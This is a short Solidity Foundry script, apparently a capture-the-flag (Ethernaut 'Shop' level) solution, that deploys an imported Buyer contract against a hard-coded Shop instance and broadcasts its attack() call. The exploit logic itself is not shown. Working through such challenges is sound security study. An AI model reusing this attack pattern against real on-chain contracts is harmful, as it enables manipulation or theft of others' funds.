//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import {Shop} from "../src/Shop.sol";
import {Buyer} from "../src/Buyer.sol";

contract AttackShop is Script {
    address instance = payable(0x718CC1371Ac1AA263cf4DB4C64bBA30C87Bac40f);

    function run() public {
        vm.startBroadcast();
        Shop shop = Shop(payable(instance));
        Buyer buyer = new Buyer(shop);

        buyer.attack();
        vm.stopBroadcast();
    }
}
